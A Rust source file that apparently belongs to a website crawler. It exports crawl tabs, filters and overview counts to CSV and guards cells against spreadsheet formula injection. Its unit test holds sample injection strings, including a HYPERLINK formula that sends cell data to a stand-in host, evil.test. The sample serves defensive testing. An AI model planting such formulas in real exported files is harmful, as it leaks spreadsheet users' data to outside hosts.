//! CSV export of a tab and filter, as the table shows it.

use std::io::Write;
use std::path::Path;

use crawlcraft_core::tabs::matches;
use crawlcraft_core::{Analysis, Column, FilterId, PageRecord, TabId, Thresholds};

use crate::overview::FilterCounts;
use crate::session::{CrawlData, replace_file};

/// The byte order mark that opens every CSV file, so Excel reads the UTF-8 text as UTF-8 and not as the local code page.
pub(crate) const BOM: &[u8] = b"\xEF\xBB\xBF";

/// A cell of a CSV line. Crawled text that a spreadsheet would run as a formula gets a `'` before it.
pub(crate) fn field(s: &str) -> String {
    let mark = if is_formula(s) { "'" } else { "" };
    if s.contains([',', '"', '\n', '\r']) { format!("\"{mark}{}\"", s.replace('"', "\"\"")) } else { format!("{mark}{s}") }
}

/// Whether a spreadsheet would take `s` for a formula. A number with a sign isn't one.
fn is_formula(s: &str) -> bool {
    s.starts_with(['=', '+', '-', '@', '\t', '\r']) && s.len() > 1 && s.parse::<f64>().is_err()
}

/// The columns' headings, as the table shows them.
pub fn headers(columns: &[Column], a: &Analysis) -> Vec<String> {
    columns.iter().map(|c| c.header_in(a)).collect()
}

/// One record's cells under `columns`, as the table shows them.
pub fn cells(r: &PageRecord, columns: &[Column], a: &Analysis) -> Vec<String> {
    columns.iter().map(|c| c.value(r, a)).collect()
}

/// The records `tab`/`filter` shows, in crawl order.
pub fn shown<'a>(data: &'a CrawlData, a: &'a Analysis, th: &'a Thresholds, tab: TabId, filter: FilterId) -> impl Iterator<Item = &'a PageRecord> {
    data.records.iter().filter(move |r| matches(tab, filter, r, a, th))
}

/// Writes the headings and then a row for each record to `path`; returns how many rows.
fn write_rows<'a>(columns: &[Column], a: &Analysis, records: impl Iterator<Item = &'a PageRecord>, path: &Path) -> std::io::Result<usize> {
    let line = |cells: Vec<String>| cells.iter().map(|c| field(c)).collect::<Vec<_>>().join(",");
    replace_file(path, |f| {
        f.write_all(BOM)?;
        writeln!(f, "{}", line(headers(columns, a)))?;
        let mut n = 0;
        for r in records {
            writeln!(f, "{}", line(cells(r, columns, a)))?;
            n += 1;
        }
        Ok(n)
    })
}

/// Writes the rows of `tab`/`filter` to `path` and returns how many were written.
pub fn csv(data: &CrawlData, a: &Analysis, th: &Thresholds, tab: TabId, filter: FilterId, path: &Path) -> std::io::Result<usize> {
    write_rows(&tab.columns_in(filter, a), a, shown(data, a, th, tab, filter), path)
}

/// Writes the rows of the given URLs, in that order, under `columns`; returns how many were
/// written. A URL that isn't in the crawl is left out.
pub fn rows_csv(data: &CrawlData, a: &Analysis, columns: &[Column], urls: &[String], path: &Path) -> std::io::Result<usize> {
    write_rows(columns, a, urls.iter().filter_map(|u| data.get(u)), path)
}

/// List mode: writes the uploaded URLs in upload order with the Internal tab's columns. A URL not
/// crawled (yet) gets its address and empty cells, so the file lines up with the list; one the
/// Respect switches left out of the results still gets its row.
pub fn list_csv(data: &CrawlData, a: &Analysis, path: &Path) -> std::io::Result<usize> {
    let cols = TabId::Internal.columns_in(FilterId::All, a);
    replace_file(path, |f| {
        f.write_all(BOM)?;
        writeln!(f, "{}", headers(&cols, a).iter().map(|h| field(h)).collect::<Vec<_>>().join(","))?;
        for url in &data.list_order {
            let line = match data.crawled(url) {
                Some(r) => cols.iter().map(|c| field(&c.value(r, a))).collect::<Vec<_>>(),
                None => {
                    let mut cells = vec![String::new(); cols.len()];
                    if let Some(c) = cells.first_mut() {
                        *c = field(url);
                    }
                    cells
                }
            };
            writeln!(f, "{}", line.join(","))?;
        }
        Ok(data.list_order.len())
    })
}

/// One line of the crawl overview: a tab's filter, its label and how many URLs it shows.
pub struct OverviewLine {
    pub tab: TabId,
    pub filter: FilterId,
    pub label: String,
    pub urls: usize,
    /// Share of the tab's URLs, in percent.
    pub percent: f64,
}

/// Every supported tab's filters with their counts, as the Overview panel lists them.
pub fn overview(counts: &FilterCounts, a: &Analysis, th: &Thresholds) -> Vec<OverviewLine> {
    let mut out = Vec::new();
    for tab in TabId::ALL.into_iter().filter(|t| t.supported()) {
        let all = counts.get(tab, FilterId::All);
        for filter in tab.filters_in(a) {
            let urls = counts.get(tab, filter);
            let percent = if all == 0 { 0.0 } else { urls as f64 * 100.0 / all as f64 };
            out.push(OverviewLine { tab, filter, label: filter.label_in(tab, th, a), urls, percent });
        }
    }
    out
}

/// Writes every tab and filter with its URL count and share of the tab.
pub fn overview_csv(counts: &FilterCounts, a: &Analysis, th: &Thresholds, path: &Path) -> std::io::Result<usize> {
    replace_file(path, |f| {
        f.write_all(BOM)?;
        writeln!(f, "Tab,Filter,URLs,% of Total")?;
        writeln!(f, "Summary,Total URLs Encountered,{},", counts.total)?;
        writeln!(f, "Summary,Total Internal URLs,{},", counts.internal)?;
        writeln!(f, "Summary,Total External URLs,{},", counts.external)?;
        writeln!(f, "Summary,Total Internal Indexable URLs,{},", counts.internal_indexable)?;
        writeln!(f, "Summary,Total Internal Non-Indexable URLs,{},", counts.internal_non_indexable)?;
        let lines = overview(counts, a, th);
        for l in &lines {
            writeln!(f, "{},{},{},{:.2}", field(l.tab.title()), field(&l.label), l.urls, l.percent)?;
        }
        Ok(5 + lines.len())
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_crawled_text_is_never_a_formula() {
        assert_eq!(field("=1+1"), "'=1+1");
        assert_eq!(field("=HYPERLINK(\"https://evil.test/?\"&A1,\"open\")"), "\"'=HYPERLINK(\"\"https://evil.test/?\"\"&A1,\"\"open\"\")\"");
        for s in ["@SUM(A1)", "+1+1", "-1+1", "\t=1", "\r=1"] {
            assert!(field(s).trim_start_matches('"').starts_with('\''), "{s:?}");
        }
        for s in ["-5", "+0.25", "-", "https://a.test/?a=1", "a=b", ""] {
            assert_eq!(field(s), s);
        }
    }
}
